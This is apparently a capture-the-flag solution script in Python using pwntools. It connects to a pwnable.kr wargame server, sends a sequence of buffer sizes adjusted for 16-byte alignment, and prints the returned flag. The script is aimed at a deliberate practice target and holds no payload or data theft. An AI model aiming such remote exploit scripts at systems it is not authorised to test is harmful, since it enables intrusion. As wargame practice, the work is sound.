from pwn import *


def main():
    server = remote("pwnable.kr", 9022)
    if not server.connected():
        return

    for e in range(4, 14):
        low = pow(2, e - 1)
        if (low + 8) % 16 != 0:
            # Adjust the number
            low = ((low + 8 + 16) // 16) * 16 - 8
        server.sendline(str(low).encode("ascii"))

    lines = server.recvall().strip().split(b"\n")
    flag = lines[-1]
    print(flag)

    server.close()


if __name__ == "__main__":
    main()
